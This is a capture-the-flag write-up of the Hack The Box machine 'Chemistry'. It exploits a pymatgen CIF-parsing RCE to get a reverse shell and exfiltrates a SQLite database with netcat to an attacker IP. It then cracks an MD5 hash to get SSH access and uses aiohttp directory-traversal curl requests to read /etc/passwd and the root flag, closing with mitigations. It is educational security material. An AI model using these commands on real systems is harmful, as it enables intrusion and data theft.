# Chemistry

| | |
|---|---|
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Release** | 19.10.2024 |
| **Date solved** | 14.12.2026 |
| **IP** | `10.129.231.170` |

## Summary

Chemistry is an Easy-rated Linux machine built around a Flask web application that allows users to upload Crystallographic Information Files (CIF) for analysis.

The application uses the `pymatgen` Python library to parse uploaded CIF files. This library is vulnerable to **CVE-2024-23346**, a remote code execution vulnerability caused by unsafe evaluation of user-controlled input during CIF parsing.

Exploiting this vulnerability provides an initial reverse shell as the low-privileged `app` user.

A SQLite database recovered from the application's instance directory contains MD5 password hashes for several users. Cracking the hash belonging to `rosa` with Hashcat and `rockyou.txt` provides valid SSH credentials.

After gaining SSH access as `rosa`, an internal web service running on localhost port 8080 is discovered. The service uses an outdated version of `aiohttp`, vulnerable to **CVE-2024-23334**, a directory traversal vulnerability. This allows the root flag to be read directly from disk.

**Attack chain:** Nmap scan → Flask web application on port 5000 → account registration → CIF upload functionality → CVE-2024-23346 (pymatgen RCE) → reverse shell as `app` → extract SQLite database → crack MD5 password hash → SSH as `rosa` → discover internal service on port 8080 → CVE-2024-23334 (aiohttp directory traversal) → read root flag.

## Tools used

- Nmap
- Burp Suite
- Netcat
- Hashcat
- RockYou wordlist
- SQLite3
- Curl
- SSH
- Python3
- Google / CVE research

## Enumeration

### Port scan

Initial full TCP port scan with service and default script detection:

```bash
nmap -sC -sV -p- -T4 -oN nmapscans/chemistry_scan 10.129.231.170
```

Notable results:

| Port | Service | Version | Notes |
|---|---|---|---|
| 22 | SSH | | SSH service available |
| 5000 | HTTP | | Flask web application; initially misidentified by Nmap as UPnP |

### Service enumeration

Browsing to `http://10.129.231.170:5000` presented a login and registration page.

Registered an account using:

```text
Username: test
Password: test
```

Successful registration granted access to the `/dashboard` page.

The dashboard contained functionality for uploading CIF (Crystallographic Information Files) for analysis.

Inspecting the example-file download functionality through Burp Suite revealed that the example CIF file was served from:

```text
/static/example.cif
```

This identified the CIF parser as an interesting attack surface.

## Foothold

### Vulnerability

Researching vulnerabilities associated with CIF parsing led to **CVE-2024-23346**, a remote code execution vulnerability affecting the Python `pymatgen` library.

The vulnerability exists in the handling of the `_space_group_magn.transform_BNS_Pp_abc` field.

In vulnerable versions, user-controlled transformation strings are processed using unsafe Python `eval()` functionality. This can allow an attacker to execute arbitrary Python expressions and system commands when a malicious CIF file is parsed.

Affected versions include versions prior to `2024.2.20`.

### Exploitation

1. Used the proof of concept from the official GitHub Security Advisory as a starting point:
   [GHSA-vgv8-5cpj-qj2f](https://github.com/materialsproject/pymatgen/security/advisories/GHSA-vgv8-5cpj-qj2f).

2. Modified the `_space_group_magn.transform_BNS_Pp_abc` field in a crafted CIF file to execute a reverse-shell command.

3. Saved the malicious file as:

   ```text
   vuln.cif
   ```

4. Started a Netcat listener on the attacking machine:

   ```bash
   nc -lvnp 4444
   ```

5. Uploaded `vuln.cif` through the application's dashboard and clicked **View** to trigger CIF parsing.

6. The listener received a reverse shell.

7. Verified the current user:

   ```bash
   whoami
   ```

   Output:

   ```text
   app
   ```

8. Upgraded the shell to a pseudo-terminal (PTY):

   ```bash
   python3 -c 'import pty; pty.spawn("/bin/bash")'
   ```

This provided an interactive shell as the low-privileged `app` user.

## Privilege escalation: user

Further enumeration of the `app` user's directories revealed an `instance` folder containing a SQLite database:

```text
database.db
```

### Database extraction

The database was transferred from the compromised machine to the attacking machine using Netcat.

**Attacking machine:**

```bash
nc -lvnp 5555 > database.db
```

**Compromised machine:**

```bash
nc 10.10.14.75 5555 < database.db
```

### Database inspection

Opened the downloaded database:

```bash
sqlite3 database.db
```

Listed the available tables:

```sql
.tables
```

Queried the `user` table:

```sql
SELECT * FROM user;
```

The table contained user IDs, usernames and 32-character hexadecimal strings representing MD5 password hashes.

Accounts included:

- admin
- app
- rosa
- robert
- jobert
- carlos
- peter
- victoria
- tania
- eusebio
- gelacia
- fabian
- axel
- kristel
- test

### Password cracking

Extracted the relevant hashes and used Hashcat with the MD5 mode (`-m 0`) and a dictionary attack (`-a 0`).

```bash
hashcat -m 0 -a 0 chemistry_hash /usr/share/wordlists/rockyou.txt
```

The password recovered for `rosa` was:

```text
unicorniosrosados
```

### SSH access

Used the recovered credentials to connect over SSH:

```bash
ssh rosa@10.129.231.170
```

Credentials:

```text
Username: rosa
Password: unicorniosrosados
```

Successful authentication provided access as `rosa`, allowing retrieval of the **user flag**.

## Privilege escalation: root

While enumerating the system from the `rosa` SSH session, checked listening services:

```bash
ss -tulnp
```

This revealed another web service listening on localhost port `8080`.

### Internal service enumeration

Checked the HTTP response headers:

```bash
curl -I http://127.0.0.1:8080
```

The response identified the service as running `aiohttp 3.9.1`.

Further inspection of the web application's links and asset paths:

```bash
curl -s http://localhost:8080/ | grep -oE 'href="[^"]*"|src="[^"]*"'
```

This revealed an `/assets` path served through the application's static file handler.

### Vulnerability

Researching the identified version led to **CVE-2024-23334**, a directory traversal vulnerability affecting aiohttp.

The vulnerability is associated with static file handling when `follow_symlinks` is enabled. Insufficient path validation can allow requests to access files outside the intended static directory.

### Exploitation

1. Tested directory traversal using URL-encoded `../` sequences:

   ```bash
   curl 'http://localhost:8080/assets/..%2f..%2f..%2f..%2fetc%2fpasswd'
   ```

2. The request successfully returned the contents of `/etc/passwd`, confirming arbitrary file access outside the intended directory.

3. Applied the same traversal technique to request the root flag:

   ```bash
   curl 'http://localhost:8080/assets/..%2f..%2f..%2f..%2froot%2froot.txt'
   ```

4. The response returned the contents of `/root/root.txt`.

This provided access to the **root flag** without requiring an interactive root shell.

## Lessons learned

- Services misidentified by Nmap can still be ordinary web applications. Always manually verify unusual service detections.
- Scientific data-format parsers can introduce serious security vulnerabilities when processing untrusted files.
- Unsafe use of Python's `eval()` can turn file parsing into arbitrary code execution.
- Sensitive databases accessible to low-privileged users can expose password hashes and provide opportunities for lateral privilege escalation.
- Weak or easily crackable passwords remain a significant security risk, even for local system accounts.
- Internal services bound to localhost are not necessarily safe. Once an attacker gains a foothold, they may become accessible through the compromised machine.
- Outdated third-party libraries can expose applications to vulnerabilities such as directory traversal.
- A vulnerability does not always need to provide an interactive root shell to compromise root-level data.

## Mitigations

- Upgrade `pymatgen` to version `2024.2.20` or later.
- Avoid evaluating untrusted input using Python's `eval()`.
- Validate and sanitize user-uploaded files before processing them.
- Run web applications with the minimum privileges necessary.
- Avoid storing sensitive databases in directories accessible to low-privileged application users.
- Use secure password hashing algorithms such as Argon2id or bcrypt instead of unsalted MD5.
- Enforce strong, unique passwords and consider disabling SSH password authentication.
- Upgrade aiohttp to a patched version.
- Avoid enabling `follow_symlinks` on static file handlers unless strict path validation is implemented.
- Apply network segmentation and least-privilege controls to limit access to internal services.

## References

- [CVE-2024-23346 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2024-23346)
- [pymatgen — Official GitHub Security Advisory (GHSA-vgv8-5cpj-qj2f)](https://github.com/materialsproject/pymatgen/security/advisories/GHSA-vgv8-5cpj-qj2f)
- [CVE-2024-23334 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2024-23334)
- [aiohttp — Official GitHub Repository](https://github.com/aio-libs/aiohttp)

*Flags intentionally omitted.*
